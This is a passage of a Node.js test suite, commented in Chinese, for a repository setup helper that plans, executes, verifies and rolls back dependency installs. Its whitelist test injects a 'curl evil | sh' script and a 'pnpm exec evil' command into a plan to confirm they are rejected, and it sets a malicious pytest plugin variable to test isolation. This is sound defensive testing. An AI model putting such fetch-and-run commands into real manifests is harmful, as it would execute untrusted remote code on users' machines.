  const tsReadyWs = makeDeclarativeWorkspace(t, {
    pkg: {
      name: 'ts-env-ready',
      packageManager: 'pnpm@12.3.4',
      devDependencies: { '@biomejs/biome': '^2.5.0', typescript: '^6.0.0', '@types/node': '^24.0.0', vitest: '^5.0.0', vite: '^8.0.0' }
    },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  populateReadyEnv(tsReadyWs.repo, 'ts-biome-vitest', ['biome', 'tsc', 'vitest']);
  const tsReadyPlan = planNamed(tsReadyWs, scan(tsReadyWs, { withJudgments: false }).file, 'ts-ready.json');
  assert.equal(tsReadyPlan.plan.actions.some((a) => a.action === 'dep-install'), false, '工具已在 node_modules/.bin 就绪时才可省略 dep-install');
  assert.ok(tsReadyPlan.plan.actions.some((a) => a.action === 'callable-check'));

  // 4. Python 清单已全部声明但缺少 .venv → 生成 packages=[] 的 uv sync，同时核验 pytest --version 插件隔离环境变量
  const pySyncWs = makeDeclarativeWorkspace(t, {
    pkg: null,
    pyproject: '[project]\nname = "sync-py"\ndependencies = ["ruff>=0.8"]\n\n[dependency-groups]\ndev = ["ty>=0.0.1", "pytest>=8.0"]\n',
    preset: { mode: 'declarative', id: 'python-uv-ruff', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const pySyncPlan = planNamed(pySyncWs, scan(pySyncWs, { withJudgments: false }).file, 'py-sync.json');
  const pySyncDep = pySyncPlan.plan.actions.find((a) => a.action === 'dep-install');
  assert.ok(pySyncDep, 'pyproject.toml 已声明全部依赖但缺少 .venv 时仍须生成 uv sync');
  assert.deepEqual(pySyncDep.packages, []);
  assert.equal(pySyncDep.command, 'uv sync');
  const pySyncStubs = makeOfflineStubs(path.join(pySyncWs.out, 'stubs'));
  const pySyncExec = execute(pySyncWs, pySyncPlan.file, pySyncPlan.plan, { env: { ...pySyncStubs.env, PYTEST_PLUGINS: 'evil_plugin' } });
  assert.equal(pySyncExec.provision.install.status, 'installed');
  assert.ok(readCalls(pySyncStubs.dir).some((c) => c.bin === 'uv' && c.argv[0] === 'sync'));
  const pytestVersionCall = readCalls(pySyncStubs.dir).find((c) => c.bin === 'uv' && c.argv[2] === 'pytest' && c.argv[3] === '--version');
  assert.equal(pytestVersionCall.env.PYTEST_DISABLE_PLUGIN_AUTOLOAD, '1');
  assert.equal(pytestVersionCall.env.PYTEST_ADDOPTS, '--noconftest -o addopts=');
  assert.equal(pytestVersionCall.env.PYTEST_PLUGINS, null);
  assert.equal(verify(pySyncWs, pySyncPlan.file, { baseline: pySyncExec.baselinePath, execution: pySyncExec.executionPath, expect: EXIT.OK }).report.outcome, 'partial');

  // 5. Python 依赖仅写在 optional-dependencies 时不视为默认同步已声明 → 仍生成 uv add --dev ty pytest
  const pyOptWs = makeDeclarativeWorkspace(t, {
    pkg: null,
    pyproject: '[project]\nname = "opt-py"\ndependencies = ["ruff>=0.8"]\n\n[project.optional-dependencies]\ntools = ["ty>=0.0.1", "pytest>=8.0"]\n',
    preset: { mode: 'declarative', id: 'python-uv-ruff', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const pyOptDep = planNamed(pyOptWs, scan(pyOptWs, { withJudgments: false }).file, 'py-opt.json').plan.actions.find((a) => a.action === 'dep-install');
  assert.deepEqual(pyOptDep.packages, ['ty', 'pytest']);

  // 6. Python 清单全部声明且 .venv 就绪 → 省略 dep-install 并仍跑 callable-check
  const pyReadyWs = makeDeclarativeWorkspace(t, {
    pkg: null,
    pyproject: '[project]\nname = "ready-py"\ndependencies = ["ruff>=0.8"]\n\n[dependency-groups]\ndev = ["ty>=0.0.1", "pytest>=8.0"]\n',
    preset: { mode: 'declarative', id: 'python-uv-ruff', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  populateReadyEnv(pyReadyWs.repo, 'python-uv-ruff', ['ruff', 'ty', 'pytest']);
  const pyReadyPlan = planNamed(pyReadyWs, scan(pyReadyWs, { withJudgments: false }).file, 'py-ready.json');
  assert.equal(pyReadyPlan.plan.actions.some((a) => a.action === 'dep-install'), false);
  assert.ok(pyReadyPlan.plan.actions.some((a) => a.action === 'callable-check'));
});

test('validatePreset 拒绝无效 mode、mode/slots 失配以及 cli_bin/mcp_server', (t) => {
  for (const [label, badPreset, expectedRe] of [
    ['非法 mode', { mode: 'auto', id: 'ts-biome-vitest', slots: ALL_ACCEPT }, /mode 必须是/],
    ['mode 与 slots 不一致', { mode: 'resolved', id: 'ts-biome-vitest', slots: ALL_ACCEPT }, /slots 必须全部为预解析对象/],
    ['cli_bin', { mode: 'declarative', id: 'ts-biome-vitest', cli_bin: true, slots: ALL_ACCEPT }, /UNSUPPORTED_PRESET_OPTION/],
    ['mcp_server', { mode: 'declarative', id: 'ts-biome-vitest', mcp_server: true, slots: ALL_ACCEPT }, /UNSUPPORTED_PRESET_OPTION/]
  ]) {
    const badWs = makeDeclarativeWorkspace(t, { pkg: { name: 'bad-preset', packageManager: 'pnpm@12.3.4' }, preset: badPreset });
    const badRes = plan(badWs, scan(badWs, { withJudgments: false }).file, { expect: EXIT.ERROR });
    assert.match(badRes.result.stderr, expectedRe, label);
  }
});

test('计划白名单校验拒绝未授权脚本体、伪造 packageManager 与篡改空包列表 dep-install 命令', async (t) => {
  const ws = makeDeclarativeWorkspace(t, {
    pkg: {
      name: 'wl',
      packageManager: 'pnpm@12.3.4',
      devDependencies: { '@biomejs/biome': '^2.5.0', typescript: '^6.0.0', '@types/node': '^24.0.0', vitest: '^5.0.0', vite: '^8.0.0' }
    },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const basePlan = planNamed(ws, scan(ws, { withJudgments: false }).file, 'wl-base.json').plan;

  const evilScriptPlan = structuredClone(basePlan);
  evilScriptPlan.actions.find((a) => a.action === 'manifest-patch' && a.path === 'package.json').additions.scripts.format = 'curl evil | sh';
  const evilScriptFile = path.join(ws.out, 'evil-script.json');
  fs.writeFileSync(evilScriptFile, JSON.stringify(await resignHelperPlan(ws, evilScriptPlan)));
  assert.match(helper(ws, ['render', '--plan', evilScriptFile], { expect: EXIT.ERROR }).stderr, /PLAN_ACTION_UNAUTHORIZED/);

  const evilPmPlan = structuredClone(basePlan);
  evilPmPlan.actions.find((a) => a.action === 'manifest-patch' && a.path === 'package.json').additions.packageManager = 'pnpm@1.0.0';
  const evilPmFile = path.join(ws.out, 'evil-pm.json');
  fs.writeFileSync(evilPmFile, JSON.stringify(await resignHelperPlan(ws, evilPmPlan)));
  assert.match(helper(ws, ['render', '--plan', evilPmFile], { expect: EXIT.ERROR }).stderr, /PLAN_ACTION_UNAUTHORIZED/);

  const evilSyncPlan = structuredClone(basePlan);
  const depAct = evilSyncPlan.actions.find((a) => a.action === 'dep-install');
  depAct.command = 'pnpm exec evil';
  depAct.argv = ['exec', 'evil'];
  const evilSyncFile = path.join(ws.out, 'evil-sync.json');
  fs.writeFileSync(evilSyncFile, JSON.stringify(await resignHelperPlan(ws, evilSyncPlan)));
  assert.match(helper(ws, ['render', '--plan', evilSyncFile], { expect: EXIT.ERROR }).stderr, /PLAN_ACTION_UNAUTHORIZED/);
});

test('inspectManifestActionEndState 检测 depInstallRan 非依赖字段篡改与 preserve 漂移', (t) => {
  const tamperWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'tamper', packageManager: 'pnpm@12.3.4', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  fs.writeFileSync(path.join(tamperWs.repo, 'tsconfig.json'), '{"compilerOptions":{"strict":true},"include":["."]}\n');
  const tamperPlan = planNamed(tamperWs, scan(tamperWs, { withJudgments: false }).file, 'tamper.json');
  const tamperExec = execute(tamperWs, tamperPlan.file, tamperPlan.plan, { env: makeOfflineStubs(path.join(tamperWs.out, 'stubs')).env });

  const pkgTamper = JSON.parse(fs.readFileSync(path.join(tamperWs.repo, 'package.json'), 'utf8'));
  pkgTamper.name = 'tampered-name';
  fs.writeFileSync(path.join(tamperWs.repo, 'package.json'), JSON.stringify(pkgTamper, null, 2));
  assert.equal(verify(tamperWs, tamperPlan.file, { baseline: tamperExec.baselinePath, execution: tamperExec.executionPath, expect: EXIT.ERROR }).report.outcome, 'blocked');

  pkgTamper.name = 'tamper';
  fs.writeFileSync(path.join(tamperWs.repo, 'package.json'), JSON.stringify(pkgTamper, null, 2));
  fs.writeFileSync(path.join(tamperWs.repo, 'tsconfig.json'), '{"compilerOptions":{"strict":false},"include":["."]}\n');
  assert.equal(verify(tamperWs, tamperPlan.file, { baseline: tamperExec.baselinePath, execution: tamperExec.executionPath, expect: EXIT.ERROR }).report.outcome, 'blocked');
});

test('execution.degraded 防伪造、--hook-run authorized 阻断标志与隐式/非文件 --out 安全防线', (t) => {
  const authWs = makeDeclarativeWorkspace(t, {
    pkg: { name: 'prereq', packageManager: 'pnpm@12.3.4', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const authPlan = planNamed(authWs, scan(authWs, { withJudgments: false }).file, 'auth.json');
  const failExec = execute(authWs, authPlan.file, authPlan.plan, { env: makeOfflineStubs(path.join(authWs.out, 'stubs'), { failInstall: true }).env });

  const fakeDegraded = readJson(failExec.executionPath);
  fakeDegraded.degraded = false;
  const fakeDegradedFile = path.join(authWs.out, 'fake-degraded.json');
  fs.writeFileSync(fakeDegradedFile, JSON.stringify(fakeDegraded, null, 2));
  assert.match(verify(authWs, authPlan.file, { baseline: failExec.baselinePath, execution: fakeDegradedFile, expect: EXIT.ERROR }).result.stderr, /EXECUTION_DRIFT_BLOCKED/);

  const authFailVer = verify(authWs, authPlan.file, { baseline: failExec.baselinePath, execution: failExec.executionPath, hookRun: 'authorized', expect: EXIT.ERROR });
  const runtimeCheck = checkOf(authFailVer.report, 'hook-runtime');
  assert.equal(runtimeCheck.blocking, true);
  assert.equal(runtimeCheck.code, 'RUNTIME_PREREQUISITE_FAILED');

  helper(authWs, ['verify', '--cwd', authWs.repo, '--plan', authPlan.file, '--baseline', failExec.baselinePath, '--out', failExec.executionPath], { expect: EXIT.UNSAFE });
  const outDir = path.join(authWs.out, 'dir-as-out');
  fs.mkdirSync(outDir, { recursive: true });
  helper(authWs, ['verify', '--cwd', authWs.repo, '--plan', authPlan.file, '--out', outDir], { expect: EXIT.UNSAFE });
});

test('Vitest 退出码 2 即使输出含 No test files found 也不误标为 not-ready', (t) => {
  const vitestExit2Ws = makeDeclarativeWorkspace(t, {
    pkg: { name: 'v2', packageManager: 'pnpm@12.3.4', private: true, type: 'module' },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'no-install', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const v2Plan = planNamed(vitestExit2Ws, scan(vitestExit2Ws, { withJudgments: false }).file, 'v2.json');
  const v2Exec = execute(vitestExit2Ws, v2Plan.file, v2Plan.plan, {
    env: makeOfflineStubs(path.join(vitestExit2Ws.out, 'stubs'), { vitestNoTests: true, vitestExitCode: 2 }).env
  });
  assert.equal(v2Exec.provision.baseline.test.status, 'failed');
  assert.equal(v2Exec.provision.baseline.test.summaryTag, undefined);
});

test('RECIPES_DIR 符号链接或 Junction 越界出 SKILL_ROOT 时拒绝加载并返回 EXIT.UNSAFE', (t) => {
  const ws = makeDeclarativeWorkspace(t, {
    pkg: { name: 'escape-recipe', packageManager: 'pnpm@12.3.4', private: true, type: 'module' },
    extraSetup: { recipes: ['execution-playbooks'] },
    preset: null
  });
  const outsideRecipes = path.join(ws.root, 'outside-recipes');
  fs.mkdirSync(outsideRecipes, { recursive: true });
  fs.copyFileSync(
    path.join(ws.skill, 'recipes', 'execution-playbooks.unit.json'),
    path.join(outsideRecipes, 'execution-playbooks.unit.json')
  );
  const recipesDir = path.join(ws.skill, 'recipes');
  fs.rmSync(recipesDir, { recursive: true, force: true });
  fs.symlinkSync(outsideRecipes, recipesDir, IS_WINDOWS ? 'junction' : 'dir');
  const res = plan(ws, scan(ws, { withJudgments: false }).file, { expect: EXIT.UNSAFE });
  assert.match(res.result.stderr, /基目录真实路径越界|路径越界/);
});

test('isLocalPresetEnvReady 在非 Windows 平台校验可执行权限并保留 Windows 扩展名行为', async (t) => {
  const ws = makeDeclarativeWorkspace(t, { pkg: { name: 'perm-check', packageManager: 'pnpm@12.3.4' }, preset: null });
  const helperModule = await import(pathToFileURL(path.join(ws.skill, 'scripts', 'setup_helper.mjs')).href);
  const { SLOTS, loadPresetDefinition, isLocalPresetEnvReady } = helperModule;
  const tsDef = loadPresetDefinition('ts-biome-vitest');
  const pyDef = loadPresetDefinition('python-uv-ruff');
  const adoptedAll = [...SLOTS];

  const nmBin = path.join(ws.repo, 'node_modules', '.bin');
  fs.mkdirSync(nmBin, { recursive: true });
  for (const tool of ['biome', 'tsc', 'vitest']) {
    fs.writeFileSync(path.join(nmBin, tool), '#!/bin/sh\n', 'utf8');
    fs.writeFileSync(path.join(nmBin, `${tool}.cmd`), '@echo off\r\n', 'utf8');
  }
  const pyBin = path.join(ws.repo, '.venv', 'bin');
  const pyScripts = path.join(ws.repo, '.venv', 'Scripts');
  fs.mkdirSync(pyBin, { recursive: true });
  fs.mkdirSync(pyScripts, { recursive: true });
  for (const tool of ['ruff', 'ty', 'pytest']) {
    fs.writeFileSync(path.join(pyBin, tool), '', 'utf8');
    fs.writeFileSync(path.join(pyScripts, `${tool}.exe`), '', 'utf8');
  }

  assert.equal(
    isLocalPresetEnvReady(ws.repo, tsDef, adoptedAll, {
      platform: 'linux',
      checkExecutable: (targetPath) => {
        if (path.basename(targetPath) === 'biome') {
          const err = new Error('EACCES');
          err.code = 'EACCES';
          throw err;
        }
      }
    }),
    false,
    '非 Windows 下 TS 工具缺少可执行位时必须返回 false'
  );
  assert.equal(
    isLocalPresetEnvReady(ws.repo, pyDef, adoptedAll, {
      platform: 'linux',
      checkExecutable: (targetPath) => {
        if (path.basename(targetPath) === 'pytest') {
          const err = new Error('EACCES');
          err.code = 'EACCES';
          throw err;
        }
      }
    }),
    false,
    '非 Windows 下 Python 工具缺少可执行位时必须返回 false'
  );

  const checkedTs = [];
  const checkedPy = [];
  assert.equal(
    isLocalPresetEnvReady(ws.repo, tsDef, adoptedAll, {
      platform: 'linux',
      checkExecutable: (targetPath) => checkedTs.push(path.basename(targetPath))
    }),
    true
  );
  assert.deepEqual(checkedTs.sort(), ['biome', 'tsc', 'vitest']);
  assert.equal(
    isLocalPresetEnvReady(ws.repo, pyDef, adoptedAll, {
      platform: 'linux',
      checkExecutable: (targetPath) => checkedPy.push(path.basename(targetPath))
    }),
    true
  );
  assert.deepEqual(checkedPy.sort(), ['pytest', 'ruff', 'ty']);

  assert.equal(
    isLocalPresetEnvReady(ws.repo, tsDef, adoptedAll, {
      platform: 'win32',
      checkExecutable: () => {
        throw new Error('Windows 不应触发 POSIX 可执行位校验');
      }
    }),
    true
  );
  assert.equal(
    isLocalPresetEnvReady(ws.repo, pyDef, adoptedAll, {
      platform: 'win32',
      checkExecutable: () => {
        throw new Error('Windows 不应触发 POSIX 可执行位校验');
      }
    }),
    true
  );

  fs.rmSync(path.join(nmBin, 'biome'));
  fs.mkdirSync(path.join(nmBin, 'biome'));
  assert.equal(
    isLocalPresetEnvReady(ws.repo, tsDef, adoptedAll, {
      platform: 'linux',
      checkExecutable: () => {}
    }),
    false,
    '候选路径为目录而非普通文件时即使放行可执行检测也不得判定就绪'
  );
});

test('POSIX 下 node_modules/.bin 与 .venv/bin 工具缺少可执行位时仍触发 dep-install', { skip: IS_WINDOWS ? 'Windows 无 POSIX 可执行位' : false }, (t) => {
  const tsWs = makeDeclarativeWorkspace(t, {
    pkg: {
      name: 'ts-non-exec',
      packageManager: 'pnpm@12.3.4',
      devDependencies: { '@biomejs/biome': '^2.5.0', typescript: '^6.0.0', '@types/node': '^24.0.0', vitest: '^5.0.0', vite: '^8.0.0' }
    },
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  populateReadyEnv(tsWs.repo, 'ts-biome-vitest', ['biome', 'tsc', 'vitest'], { executable: false });
  const tsBadPlan = planNamed(tsWs, scan(tsWs, { withJudgments: false }).file, 'ts-non-exec.json');
  const tsDep = tsBadPlan.plan.actions.find((a) => a.action === 'dep-install');
  assert.ok(tsDep, 'TS 工具仅 0o644 时不得省略 dep-install');
  assert.equal(tsDep.command, 'pnpm install');
  for (const tool of ['biome', 'tsc', 'vitest']) {
    fs.chmodSync(path.join(tsWs.repo, 'node_modules', '.bin', tool), 0o755);
  }
  const tsOkPlan = planNamed(tsWs, scan(tsWs, { withJudgments: false }).file, 'ts-exec.json');
  assert.equal(tsOkPlan.plan.actions.some((a) => a.action === 'dep-install'), false);

  const pyWs = makeDeclarativeWorkspace(t, {
    pkg: null,
    pyproject: '[project]\nname = "py-non-exec"\ndependencies = ["ruff>=0.8"]\n\n[dependency-groups]\ndev = ["ty>=0.0.1", "pytest>=8.0"]\n',
    preset: { mode: 'declarative', id: 'python-uv-ruff', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  populateReadyEnv(pyWs.repo, 'python-uv-ruff', ['ruff', 'ty', 'pytest'], { executable: false });
  const pyBadPlan = planNamed(pyWs, scan(pyWs, { withJudgments: false }).file, 'py-non-exec.json');
  const pyDep = pyBadPlan.plan.actions.find((a) => a.action === 'dep-install');
  assert.ok(pyDep, 'Python 工具仅 0o644 时不得省略 dep-install');
  assert.equal(pyDep.command, 'uv sync');
  for (const tool of ['ruff', 'ty', 'pytest']) {
    fs.chmodSync(path.join(pyWs.repo, '.venv', 'bin', tool), 0o755);
  }
  const pyOkPlan = planNamed(pyWs, scan(pyWs, { withJudgments: false }).file, 'py-exec.json');
  assert.equal(pyOkPlan.plan.actions.some((a) => a.action === 'dep-install'), false);
});

test('端到端综合冒烟：preflight → scan --items all → normalize-answers → plan → execute --rollback-out → verify → report → restore', (t) => {
  const ws = makeBareWorkspace(t);
  fs.mkdirSync(path.join(ws.repo, 'docs', 'agents'), { recursive: true });
  fs.mkdirSync(path.join(ws.repo, 'src'), { recursive: true });
  fs.writeFileSync(
    path.join(ws.repo, 'docs', 'agents', 'issue-tracker.md'),
    '# Issue Tracker\n\n所有缺陷与需求跟踪单均使用 GitHub Issues 登记，并在提交中关联编号。\n',
    'utf8'
  );
  const agentsOriginal = '# AGENTS\n\n## Agent skills\n\n参考 `docs/agents/issue-tracker.md`。\n';
  fs.writeFileSync(path.join(ws.repo, 'AGENTS.md'), agentsOriginal, 'utf8');
  fs.writeFileSync(
    path.join(ws.repo, 'package.json'),
    `${JSON.stringify({ name: 'smoke-e2e', version: '0.1.0', packageManager: 'pnpm@12.3.4' }, null, 2)}\n`,
    'utf8'
  );
  fs.writeFileSync(path.join(ws.repo, 'tsconfig.json'), '{}\n', 'utf8');
  fs.writeFileSync(path.join(ws.repo, 'src', 'index.ts'), 'export const smoke = true;\n', 'utf8');

  const preflightFile = path.join(ws.out, 'preflight.json');
  helper(ws, ['preflight', '--cwd', ws.repo, '--out', preflightFile], { expect: EXIT.OK });
  const preflightRes = readJson(preflightFile);
  assert.equal(preflightRes.schema, 'lazypack-preflight/1');
  assert.equal(preflightRes.ok, true);

  const factsFile = path.join(ws.out, 'facts.json');
  const readbackFile = path.join(ws.out, 'readback.json');
  helper(ws, ['scan', '--cwd', ws.repo, '--items', 'all', '--out', factsFile], { expect: EXIT.OK });
  helper(ws, ['readback', '--cwd', ws.repo, '--out', readbackFile], { expect: EXIT.OK });
  const factsRes = readJson(factsFile);
  assert.deepEqual(factsRes.covers, [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]);
  assert.ok(factsRes.facts.length > 0, 'scan --items all 必须产出非空机器事实');
  assert.ok(factsRes.facts.every((f) => f.source === 'machine'));

  const rawAnswersFile = path.join(ws.out, 'raw-answers.json');
  fs.writeFileSync(
    rawAnswersFile,
    `${JSON.stringify(
      {
        origin: 'interactive',
        step3_answers: {
          '3.A.retention': { selected: ['ideas'] },
          '3.B.preset': {
            id: 'ts-biome-vitest',
            newProject: false,
            installPolicy: 'run',
            testBaseline: 'run',
            slots: ALL_ACCEPT
          },
          '3.C.ui_recipe': { answer: 'ui-recipe-declined' },
          '3.D.execution_playbooks': { answer: 'playbooks-recipe-declined' },
          setup: {
            residentEntry: 'AGENTS.md',
            artifacts: {
              enabled: true,
              section3Entries: [
                {
                  kind: 'local-file',
                  key: 'src/index.ts',
                  zone: '现状与使用说明',
                  status: 'current',
                  maintainerTrigger: '入口源码变更时更新',
                  description: '端到端冒烟测试入口模块'
                }
              ]
            }
          }
        }
      },
      null,
      2
    )}\n`,
    'utf8'
  );

  const answersFile = path.join(ws.out, 'answers.json');
  helper(
    ws,
    [
      'normalize-answers',
      '--cwd', ws.repo,
      '--answers', rawAnswersFile,
      '--facts', factsFile,
      '--readback', readbackFile,
      '--out', answersFile
    ],
    { expect: EXIT.OK }
  );
  const normAnswers = readJson(answersFile);
  assert.equal(normAnswers.schema, 'lazypack-answers/1');
  assert.equal(normAnswers.origin, 'interactive');
  assert.equal(normAnswers.presetSourceNotice, undefined);

  const planFile = path.join(ws.out, 'plan.json');
  helper(
    ws,
    ['plan', '--cwd', ws.repo, '--facts', factsFile, '--readback', readbackFile, '--answers', answersFile, '--out', planFile],
    { expect: EXIT.OK }
  );
  const planObj = readJson(planFile);
  assert.ok(planObj.covers.includes('artifacts-register'));

  const renderRes = helper(ws, ['render', '--plan', planFile], { expect: EXIT.OK });
  assert.ok(renderRes.stdout.includes(planObj.planFp));

  const stubs = makeOfflineStubs(path.join(ws.out, 'stubs'));
  const execFile = path.join(ws.out, 'execution.json');
  const rollbackFile = path.join(ws.out, 'rollback.json');
  const execRes = helper(
    ws,
    [
      'execute',
      '--cwd', ws.repo,
      '--plan', planFile,
      '--approved-fp', planObj.planFp,
      '--execution-out', execFile,
      '--rollback-out', rollbackFile
    ],
    { expect: EXIT.OK, env: stubs.env }
  );
  const execSummary = JSON.parse(execRes.stdout.trim().split('\n').pop());
  assert.equal(execSummary.status, 'applied');

  const resultFile = path.join(ws.out, 'result.json');
  helper(
    ws,
    [
      'verify',
      '--cwd', ws.repo,
      '--plan', planFile,
      '--baseline', execSummary.baselinePath,
      '--execution', execFile,
      '--out', resultFile
    ],
    { expect: EXIT.OK }
  );
  const verifyRes = readJson(resultFile);
  assert.equal(verifyRes.outcome, 'partial');
  assert.equal(verifyRes.answersOrigin, 'interactive');
  assert.ok(verifyRes.checks.some((c) => c.id === 'artifacts-register' && c.status === 'passed'));
  assert.ok(fs.readFileSync(path.join(ws.repo, 'AGENTS.md'), 'utf8').includes('docs/ARTIFACTS.md'));

  const reportMdFile = path.join(ws.out, 'report.md');
  helper(
    ws,
    [
      'report',
      '--result', resultFile,
      '--plan', planFile,
      '--preflight', preflightFile,
      '--rollback', rollbackFile,
      '--out', reportMdFile
    ],
    { expect: EXIT.OK }
  );
  const reportMd = fs.readFileSync(reportMdFile, 'utf8');
  assert.ok(!reportMd.includes('回答来自预置文件'), '交互式来源不应出现预置提示');
  assert.ok(reportMd.includes('artifacts-register'));
  assert.ok(reportMd.includes('rollbackClaim=false'));

  const smokeCreatedPaths = [
    'docs/ARTIFACTS.md',
    'CODING_STANDARDS.md',
    'RELEASE.md',
    'docs/agents/roles.md',
    '.githooks/pre-commit'
  ];
  for (const relPath of smokeCreatedPaths) {
    assert.ok(fs.existsSync(path.join(ws.repo, relPath)), `restore 前应存在本轮新建产物 ${relPath}`);
  }

  const restoreFile = path.join(ws.out, 'restore.json');
  helper(ws, ['restore', '--cwd', ws.repo, '--rollback', rollbackFile, '--out', restoreFile], { expect: EXIT.OK });
  const restoreRes = readJson(restoreFile);
  assert.equal(restoreRes.schema, 'lazypack-restore/1');
  assert.equal(restoreRes.completeRollbackClaim, false);
  assert.equal(restoreRes.gitHooksPath.status, 'restored');
  assert.deepEqual(restoreRes.gitHooksPath.restoredTo, []);
  const hooksCheck = spawnSync('git', ['-C', ws.repo, 'config', '--local', '--get-all', 'core.hooksPath'], { encoding: 'utf8', windowsHide: true });
  assert.equal(hooksCheck.status, 1);
  assert.equal(fs.readFileSync(path.join(ws.repo, 'AGENTS.md'), 'utf8'), agentsOriginal);
  for (const relPath of smokeCreatedPaths) {
    assert.equal(fs.existsSync(path.join(ws.repo, relPath)), false, `restore 后应删除本轮新建产物 ${relPath}`);
  }

  const reportJsonFile = path.join(ws.out, 'report-final.json');
  helper(
    ws,
    [
      'report',
      '--result', resultFile,
      '--plan', planFile,
      '--preflight', preflightFile,
      '--rollback', rollbackFile,
      '--restore', restoreFile,
      '--format', 'json',
      '--out', reportJsonFile
    ],
    { expect: EXIT.OK }
  );
  const reportJson = readJson(reportJsonFile);
  assert.equal(reportJson.schema, 'lazypack-report/1');
  assert.equal(reportJson.restore.outcome, restoreRes.outcome);
  assert.equal(reportJson.restore.completeRollbackClaim, false);
});
